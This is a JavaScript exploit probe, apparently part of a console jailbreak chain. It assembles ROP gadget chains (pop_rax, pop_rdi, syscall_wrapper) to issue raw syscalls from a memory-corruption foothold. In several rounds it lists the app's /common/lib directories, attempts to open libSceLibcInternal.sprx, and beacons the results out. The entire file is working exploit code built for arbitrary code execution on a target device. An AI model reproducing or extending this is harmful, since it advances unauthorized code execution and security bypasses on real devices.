// probe201 — list <app>/common/lib and <app>/common_ex/lib, and try the
// libc library open.  probe200's direct library open failed; this shows the
// real names and the open errno.
//
//   round 0: randomized_path(0, pbuf, &len)
//   round 1: pbuf += "/common/lib";    open(O_DIRECTORY); getdents; close
//   round 2: pbuf += "/common_ex/lib"; open(O_DIRECTORY); getdents; close
//   round 3: pbuf += "/common/lib/libSceLibcInternal.sprx"; open(O_RDONLY)
const p201_SYS_OPEN = 5;
const p201_SYS_CLOSE = 6;
const p201_SYS_GETDENTS = 0x110;
const p201_SYS_RANDOMIZED_PATH = 0x25a;
const p201_O_RDONLY = 0;
const p201_O_DIRECTORY = 0x20000;

globalThis.POC_ROUNDS = 4;
globalThis.POC_QUIET = false;

let p201_pbuf = 0;
let p201_lenptr = 0;
let p201_dbuf1 = 0;
let p201_dbuf2 = 0;
let p201_fd = 0;
let p201_count1 = 0;
let p201_count2 = 0;
let p201_open_ret = 0;
let p201_lib_ret = 0;

function p201_u32(addr) {
  return stage_view.getUint32(addr - native_context.stage.backing, true);
}

function p201_u64(addr) {
  const off = addr - native_context.stage.backing;
  return BigInt(stage_view.getUint32(off, true)) | (BigInt(stage_view.getUint32(off + 4, true)) << 32n);
}

function p201_qword(text, index) {
  let v = 0n;
  for (let j = 0; j < 8; j++) {
    const c = index + j < text.length ? text.charCodeAt(index + j) : 0;
    v |= BigInt(c) << BigInt(8 * j);
  }
  return v;
}

function p201_write_string_raw(T, addr, text) {
  const words = [];
  for (let i = 0; i < text.length; i += 8) {
    words.push(T.pop_rax, p201_qword(text, i), T.pop_rdi, addr + i, T.store_rax);
  }
  return { raw: words, tag: 'path' };
}

function p201_call(T, rax, args) {
  const regs = [T.pop_rdi, T.pop_rsi, T.pop_rdx, T.pop_rcx, T.pop_r8, T.pop_r9];
  const raw = [T.pop_rax, rax];
  for (let i = 0; i < args.length; i++) raw.push(regs[i], args[i]);
  raw.push(T.syscall_wrapper);
  return raw;
}

function p201_fd_call(T, rax, rest) {
  const raw = [T.pop_rdi, p201_fd, T.mov_rax_ptr_rdi, T.mov_rdi_rax, T.pop_rax, rax];
  for (const word of rest) raw.push(word);
  raw.push(T.syscall_wrapper);
  return raw;
}

function p201_open(T, flags, ret_slot, tag) {
  const raw = p201_call(T, p201_SYS_OPEN, [p201_pbuf, flags]);
  raw.push(T.pop_rdi, p201_fd, T.store_rax);
  raw.push(T.pop_rdi, ret_slot, T.store_rax);
  return { raw, tag };
}

function poc_prepare() {
  p201_pbuf = malloc(0x100);
  p201_lenptr = malloc(4);
  p201_dbuf1 = malloc(0x1000);
  p201_dbuf2 = malloc(0x1000);
  p201_fd = malloc(8);
  p201_count1 = malloc(8);
  p201_count2 = malloc(8);
  p201_open_ret = malloc(8);
  p201_lib_ret = malloc(8);
  for (let i = 0; i < 0x100; i++) write8(p201_pbuf + i, 0);
  write32(p201_lenptr, 0);
  for (let i = 0; i < 0x1000; i++) {
    write8(p201_dbuf1 + i, 0);
    write8(p201_dbuf2 + i, 0);
  }
  write64(p201_fd, 0);
  write64(p201_count1, 0);
  write64(p201_count2, 0);
  write64(p201_open_ret, 0);
  write64(p201_lib_ret, 0);

  globalThis.PROBE_OUTPUTS = [];
}

function poc_run() {
  const T = native_context.targets;
  const round = globalThis.POC_ROUND;

  if (round === 0) {
    return [
      { rax: p201_SYS_RANDOMIZED_PATH, address: T.syscall_wrapper, args: [0, p201_pbuf, p201_lenptr], tag: 'randomized_path' },
    ];
  }

  if (round === 1 || round === 2) {
    const suffix = round === 1 ? '/common/lib' : '/common_ex/lib';
    const dbuf = round === 1 ? p201_dbuf1 : p201_dbuf2;
    const count = round === 1 ? p201_count1 : p201_count2;
    return [
      p201_write_string_raw(T, p201_pbuf + 10, suffix),
      p201_open(T, p201_O_RDONLY | p201_O_DIRECTORY, p201_open_ret, 'open_dir'),
      { raw: p201_fd_call(T, p201_SYS_GETDENTS, [T.pop_rsi, dbuf, T.pop_rdx, 0x1000]), tag: 'getdents' },
      { raw: [T.pop_rdi, count, T.store_rax], tag: 'save_count' },
      { raw: p201_fd_call(T, p201_SYS_CLOSE, []), tag: 'close_dir' },
    ];
  }

  return [
    p201_write_string_raw(T, p201_pbuf + 10, '/common/lib/libSceLibcInternal.sprx'),
    p201_open(T, p201_O_RDONLY, p201_lib_ret, 'open_lib'),
    { raw: p201_fd_call(T, p201_SYS_CLOSE, []), tag: 'close_lib' },
  ];
}

function p201_parse(dbuf, count) {
  const base = native_context.stage.backing;
  let off = 0;
  let out = '';
  let guard = 0;
  while (off + 8 <= count && guard < 64) {
    const reclen = stage_view.getUint16(dbuf - base + off + 4, true);
    const namlen = stage_view.getUint8(dbuf - base + off + 7);
    let name = '';
    for (let i = 0; i < namlen && i < 64; i++) {
      const c = stage_view.getUint8(dbuf - base + off + 8 + i);
      name += c >= 32 && c < 127 ? String.fromCharCode(c) : '?';
    }
    out += name + ',';
    if (reclen <= 0) break;
    off += reclen;
    guard++;
  }
  return out;
}

function poc_done() {
  return globalThis.POC_ROUND + 1 >= 4;
}

function poc_finish() {
  const c1 = p201_u32(p201_count1);
  const c2 = p201_u32(p201_count2);
  beacon(
    'P201',
    `len=${p201_u32(p201_lenptr)}|open_ret=0x${p201_u64(p201_open_ret).toString(16)}|c1=${c1}|lib=${p201_parse(p201_dbuf1, c1)}|c2=${c2}|lib2=${p201_parse(p201_dbuf2, c2)}|lib_ret=0x${p201_u64(p201_lib_ret).toString(16)}`,
  );
}
